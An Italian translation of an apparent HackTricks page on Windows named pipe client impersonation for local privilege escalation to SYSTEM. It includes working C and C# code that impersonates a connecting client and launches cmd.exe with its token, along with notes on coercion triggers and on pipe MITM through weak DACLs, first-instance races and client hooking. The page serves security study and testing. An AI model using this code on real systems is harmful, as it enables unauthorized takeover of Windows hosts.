# <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>Falsificazione dell'identità di un client Named Pipe

{{#include ../../banners/hacktricks-training.md}}

L'impersonificazione del client di una named pipe è una tecnica di elevazione dei privilegi locale che consente al thread del server della named pipe di adottare il contesto di sicurezza di un client che vi si connette. In pratica, un utente malintenzionato in grado di eseguire codice con SeImpersonatePrivilege può indurre un client con privilegi (ad es. un servizio SYSTEM) a connettersi a una pipe sotto il suo controllo e a chiamare ImpersonateNamedPipeClient, duplicare il token ottenuto trasformandolo in un token primario e avviare un processo come client (spesso NT AUTHORITY\SYSTEM).<sup>[[2]](#references)</sup>

Questa pagina si concentra sulla tecnica di base. Per catene di exploit complete che inducono SYSTEM a connettersi alla tua pipe, consulta le pagine della famiglia Potato citate di seguito.

## <span class="translation-source-anchor" id="tldr"></span>In breve
- Crea una named pipe: \\.\pipe\<random> e attendi una connessione.
- Induci un componente con privilegi a connettersi (spooler/DCOM/EFSRPC/ecc.).
- Leggi almeno un messaggio dalla pipe, quindi chiama ImpersonateNamedPipeClient.
- Apri il token di impersonificazione dal thread corrente, chiama DuplicateTokenEx(TokenPrimary) e CreateProcessWithTokenW/CreateProcessAsUser per avviare un processo SYSTEM.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="requirements-and-key-apis"></span>Requisiti e API principali
- Privilegi generalmente necessari per il processo/thread chiamante:
  - SeImpersonatePrivilege per impersonare correttamente un client connesso e usare CreateProcessWithTokenW.
  - In alternativa, dopo aver impersonato SYSTEM, puoi usare CreateProcessAsUser, che potrebbe richiedere SeAssignPrimaryTokenPrivilege e SeIncreaseQuotaPrivilege (privilegi disponibili quando impersoni SYSTEM).
- API principali utilizzate:<sup>[[1]](#references)[[4]](#references)</sup>
  - CreateNamedPipe / ConnectNamedPipe
  - ReadFile/WriteFile (prima di impersonare, è necessario leggere almeno un messaggio)
  - ImpersonateNamedPipeClient e RevertToSelf
  - ApriTokenThread, DuplicaTokenEx(TokenPrimario)
  - CreateProcessWithTokenW o CreateProcessAsUser
- Livello di impersonificazione: per eseguire azioni utili localmente, il client deve consentire SecurityImpersonation (impostazione predefinita per molti client RPC/di named pipe locali). I client possono ridurlo specificando SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION all'apertura della pipe.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="minimal-win32-workflow-c"></span>Flusso di lavoro Win32 minimo (C)
```c
// Minimal skeleton (no error handling hardening for brevity)
#include <windows.h>
#include <stdio.h>

int main(void) {
    LPCSTR pipe = "\\\\.\\pipe\\evil";
    HANDLE hPipe = CreateNamedPipeA(
        pipe,
        PIPE_ACCESS_DUPLEX,
        PIPE_TYPE_MESSAGE | PIPE_READMODE_MESSAGE | PIPE_WAIT,
        1, 0, 0, 0, NULL);

    if (hPipe == INVALID_HANDLE_VALUE) return 1;

    // Wait for privileged client to connect (see Triggers section)
    if (!ConnectNamedPipe(hPipe, NULL)) return 2;

    // Read at least one message before impersonation
    char buf[4]; DWORD rb = 0; ReadFile(hPipe, buf, sizeof(buf), &rb, NULL);

    // Impersonate the last message sender
    if (!ImpersonateNamedPipeClient(hPipe)) return 3; // ERROR_CANNOT_IMPERSONATE==1368

    // Extract and duplicate the impersonation token into a primary token
    HANDLE impTok = NULL, priTok = NULL;
    if (!OpenThreadToken(GetCurrentThread(), TOKEN_ALL_ACCESS, FALSE, &impTok)) return 4;
    if (!DuplicateTokenEx(impTok, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &priTok)) return 5;

    // Spawn as the client (often SYSTEM). CreateProcessWithTokenW requires SeImpersonatePrivilege.
    STARTUPINFOW si = { .cb = sizeof(si) }; PROCESS_INFORMATION pi = {0};
    if (!CreateProcessWithTokenW(priTok, LOGON_NETCREDENTIALS_ONLY,
                                 L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL,
                                 0, NULL, NULL, &si, &pi)) {
        // Fallback: CreateProcessAsUser after you already impersonated SYSTEM
        CreateProcessAsUserW(priTok, L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL,
                             NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);
    }

    RevertToSelf(); // Restore original context
    return 0;
}
```
Notes:
- Se ImpersonateNamedPipeClient restituisce ERROR_CANNOT_IMPERSONATE (1368), assicurati di aver prima letto dalla pipe e che il client non abbia limitato l'impersonificazione al livello Identification.
- Per creare un token primario adatto all'avvio di processi, preferisci DuplicateTokenEx con SecurityImpersonation e TokenPrimary.

## <span class="translation-source-anchor" id="net-quick-example"></span>Esempio rapido in .NET
In .NET, NamedPipeServerStream può impersonare un client tramite RunAsClient. Dopo aver avviato l’impersonificazione, duplica il token del thread e crea un processo.
```csharp
using System; using System.IO.Pipes; using System.Runtime.InteropServices; using System.Diagnostics;
class P {
  [DllImport("advapi32", SetLastError=true)] static extern bool OpenThreadToken(IntPtr t, uint a, bool o, out IntPtr h);
  [DllImport("advapi32", SetLastError=true)] static extern bool DuplicateTokenEx(IntPtr e, uint a, IntPtr sd, int il, int tt, out IntPtr p);
  [DllImport("advapi32", SetLastError=true, CharSet=CharSet.Unicode)] static extern bool CreateProcessWithTokenW(IntPtr hTok, int f, string app, string cmd, int c, IntPtr env, string cwd, ref ProcessStartInfo si, out Process pi);
  static void Main(){
    using var s = new NamedPipeServerStream("evil", PipeDirection.InOut, 1);
    s.WaitForConnection();
    // Ensure client sent something so the token is available
    s.RunAsClient(() => {
      IntPtr t; if(!OpenThreadToken(Process.GetCurrentProcess().Handle, 0xF01FF, false, out t)) return; // TOKEN_ALL_ACCESS
      IntPtr p; if(!DuplicateTokenEx(t, 0xF01FF, IntPtr.Zero, 2, 1, out p)) return; // SecurityImpersonation, TokenPrimary
      var psi = new ProcessStartInfo("C\\Windows\\System32\\cmd.exe");
      Process pi; CreateProcessWithTokenW(p, 2, null, null, 0, IntPtr.Zero, null, ref psi, out pi);
    });
  }
}
```

## <span class="translation-source-anchor" id="common-triggerscoercions-to-get-system-to-your-pipe"></span>Trigger e tecniche di coercizione comuni per far connettere SYSTEM alla pipe
Queste tecniche inducono servizi privilegiati a connettersi alla tua named pipe, così puoi impersonarli:
- Trigger RPC dello Spooler di stampa (PrintSpoofer)
- Varianti di attivazione DCOM/riflessione NTLM (RoguePotato/JuicyPotato[NG], GodPotato)
- Pipe EFSRPC (EfsPotato/SharpEfsPotato)

Consulta qui i dettagli sull’uso e la compatibilità:

-
{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}
-
{{#ref}}
juicypotato.md
{{#endref}}

Se ti serve un esempio completo di creazione della pipe e impersonificazione per avviare un processo come SYSTEM tramite un trigger di servizio, consulta:

-
{{#ref}}
from-high-integrity-to-system-with-name-pipes.md
{{#endref}}
-
{{#ref}}
service-triggers.md
{{#endref}}

## <span class="translation-source-anchor" id="named-pipe-ipc-abuse--mitm-acls-first-instance-races-client-hooking"></span>Abuso di IPC tramite named pipe e MITM (ACL, race first-instance, hooking dei client)

Quando un servizio privilegiato e un processo con privilegi ridotti comunicano tramite `\\.\pipe\...`, tratta la pipe come qualsiasi altro confine IPC non attendibile. Oltre alla classica impersonificazione lato server, ACL deboli delle pipe, flag di creazione non sicuri e decisioni di attendibilità lato client possono trasformarsi in primitive di escalation dei privilegi locali.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="enumerate-candidate-pipes-first"></span>Per prima cosa, elenca le pipe candidate
- Elenca rapidamente le pipe da PowerShell: `Get-ChildItem \\.\pipe\`
- Sysinternals `pipelist64.exe` è utile per individuare il numero di istanze e le pipe a istanza singola.
- Dai la priorità ai nomi usati dai servizi eseguiti come `SYSTEM`, in particolare helper, updater, launcher e broker dell’interfaccia utente.

### <span class="translation-source-anchor" id="mitm-via-permissive-dacls-and-extra-pipe-instances"></span>MITM tramite DACL permissive e istanze aggiuntive della pipe
- Qualsiasi processo in grado di comunicare con un server privilegiato può già eseguire fuzzing del protocollo e cercare operazioni privilegiate.<sup>[[7]](#references)</sup>
- Il caso più interessante si verifica quando la DACL concede `FILE_GENERIC_WRITE`/`GENERIC_WRITE` sull’oggetto pipe. Nelle named pipe, questo include implicitamente `FILE_CREATE_PIPE_INSTANCE` (`FILE_APPEND_DATA` condivide lo stesso bit), quindi un aggressore può creare un’altra istanza server con lo stesso nome.
- Poiché le istanze vengono abbinate in ordine FIFO, le istanze create dall’aggressore e quelle legittime possono alternarsi: crea un’istanza non autorizzata con `CreateNamedPipe`, quindi apri la stessa pipe con `CreateFile` e attendi che un client legittimo si colleghi all’istanza server non autorizzata.
- Risultato: osservare, modificare, inoltrare o desincronizzare il traffico IPC privilegiato senza dover controllare il processo server originale.

### <span class="translation-source-anchor" id="first-instance-race-on-pipe-security-descriptors"></span>Race first-instance sui descrittori di sicurezza delle pipe
- `lpSecurityAttributes` definisce la DACL solo quando viene creata la prima istanza di un nome di pipe.<sup>[[4]](#references)[[7]](#references)</sup>
- Se un servizio privilegiato si avvia in ritardo e non usa `FILE_FLAG_FIRST_PIPE_INSTANCE`, un aggressore può creare in anticipo il nome della pipe con una DACL permissiva, quindi lasciare che il servizio crei altre istanze nel contesto di sicurezza scelto dall’aggressore.
- Questo trasforma l'avvio del servizio in una race condition: aggiudicati la prima istanza, poi connettiti ai client successivi o intercettali con un attacco MITM usando l'ACL indebolita.
- Mitigazione per i difensori e punto chiave da verificare per gli attaccanti: controlla se `CreateNamedPipe(..., dwOpenMode, ...)` include `FILE_FLAG_FIRST_PIPE_INSTANCE`. In caso contrario, verifica se è possibile creare la pipe in anticipo, prima dell'avvio del servizio.

### <span class="translation-source-anchor" id="pidsignature-checks-are-hardening-not-a-boundary"></span>I controlli su PID e firma sono misure di hardening, non un confine di sicurezza
- Alcuni prodotti tentano di limitare l'accesso controllando `GetNamedPipeClientProcessId`, il percorso dell'immagine del processo o il firmatario Authenticode del client che si connette.<sup>[[7]](#references)</sup>
- Questo aiuta solo finché non ti inietti nel client legittimo: una volta entrato nel processo attendibile, erediti esattamente il contesto di PID, immagine e firma previsto dal server.
- Nelle app desktop suddivise in più processi, strumentare il processo UI/helper a privilegi ridotti è spesso più facile che attaccare direttamente il servizio `SYSTEM`.

### <span class="translation-source-anchor" id="hook-the-client-according-to-its-io-model"></span>Aggancia il client in base al modello di I/O
- I/O sincrono: intercetta `NtWriteFile` prima che la chiamata di sistema consumi il buffer e ispeziona/modifica `NtReadFile` al suo ritorno.<sup>[[7]](#references)</sup>
- I/O overlapped: memorizza `OVERLAPPED`/`IoStatusBlock` rilevati in `NtReadFile`, quindi ispeziona il buffer dopo `GetOverlappedResult` o al completamento dell'attesa pertinente.
- Porte di completamento: `GetQueuedCompletionStatus` raggiunge `NtRemoveIoCompletion`; il valore restituito di `ApcContext` rimanda a `OVERLAPPED` usato dalla lettura originale, il punto di appoggio giusto per individuare il buffer ora popolato.
- Routine di completamento (`ReadFileEx`): la callback di completamento viene recapitata come APC. Se vuoi manomettere i dati restituiti o iniettare risposte sintetiche, aggancia la routine di completamento reale e, per l'iniezione personalizzata, usa un dispatcher `QueueUserAPC` con un solo argomento che ricostruisca i 3 argomenti previsti dalla routine.<sup>[[5]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="tooling-notes"></span>Note sugli strumenti
- [pipetap](https://sensepost.com/blog/2025/pipetap-a-windows-named-pipe-proxy-tool/) instrada il traffico delle named pipe tramite una DLL helper iniettata e offre un flusso di lavoro simile a Burp per modificare e riprodurre le richieste.<sup>[[6]](#references)</sup>
- [thats_no_pipe](https://github.com/synacktiv/thats_no_pipe) adotta un approccio basato su Frida e si concentra sull'hooking di `NtReadFile`/`NtWriteFile` e sui punti di aggancio asincroni/di completamento descritti sopra, quindi inoltra il traffico a un flusso di lavoro di modifica basato su WebSocket.<sup>[[7]](#references)[[8]](#references)</sup>

```bash
pip install pipetap
```

```python
import pipetap
client = pipetap.Client(("127.0.0.1", 47001))
client.write(b"OP\x00\x01...")
```

### <span class="translation-source-anchor" id="operational-considerations"></span>Considerazioni operative
- Le named pipe hanno una latenza ridotta; pause prolungate durante la modifica dei buffer possono causare deadlock nei servizi fragili.<sup>[[7]](#references)</sup>
- I client basati su I/O overlapped, porte di completamento o APC richiedono hook diversi dai semplici detour di `ReadFile`/`WriteFile`.
- L'iniezione nel client attendibile è rumorosa e in genere è meglio riservarla allo sviluppo di exploit, al reverse engineering dei protocolli o ai test fuzzing in laboratorio locale.

## <span class="translation-source-anchor" id="troubleshooting-and-gotchas"></span>Risoluzione dei problemi e insidie
- Devi leggere almeno un messaggio dalla pipe prima di chiamare ImpersonateNamedPipeClient; altrimenti riceverai ERROR_CANNOT_IMPERSONATE (1368).<sup>[[1]](#references)</sup>
- Se il client si connette con SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION, il server non può eseguire un'impersonificazione completa; controlla il livello di impersonificazione del token tramite GetTokenInformation(TokenImpersonationLevel).<sup>[[3]](#references)</sup>
- CreateProcessWithTokenW richiede SeImpersonatePrivilege per il chiamante. Se la chiamata non riesce con ERROR_PRIVILEGE_NOT_HELD (1314), usa CreateProcessAsUser dopo aver già impersonato SYSTEM.
- Se applichi misure di hardening alla pipe, assicurati che il relativo descrittore di sicurezza consenta al servizio di destinazione di connettersi; per impostazione predefinita, le pipe in \\.\pipe sono accessibili in base alla DACL del server.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Documentazione di Windows: ImpersonateNamedPipeClient](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-impersonatenamedpipeclient)
- [2] [ired.team: escalation dei privilegi tramite named pipe di Windows](https://ired.team/offensive-security/privilege-escalation/windows-namedpipes-privilege-escalation)
- [3] [Microsoft: sicurezza e diritti di accesso delle named pipe](https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipe-security-and-access-rights)
- [4] [Microsoft: funzione CreateNamedPipe](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createnamedpipea)
- [5] [Microsoft: server named pipe con routine di completamento](https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipe-server-using-completion-routines)
- [6] [pipetap – uno strumento proxy per le named pipe di Windows](https://sensepost.com/blog/2025/pipetap-a-windows-named-pipe-proxy-tool/)
- [7] [Synacktiv: intercettazione delle named pipe di Windows](https://www.synacktiv.com/en/publications/hooking-windows-named-pipes.html)
- [8] [Synacktiv: non è una pipe](https://github.com/synacktiv/thats_no_pipe)

{{#include ../../banners/hacktricks-training.md}}
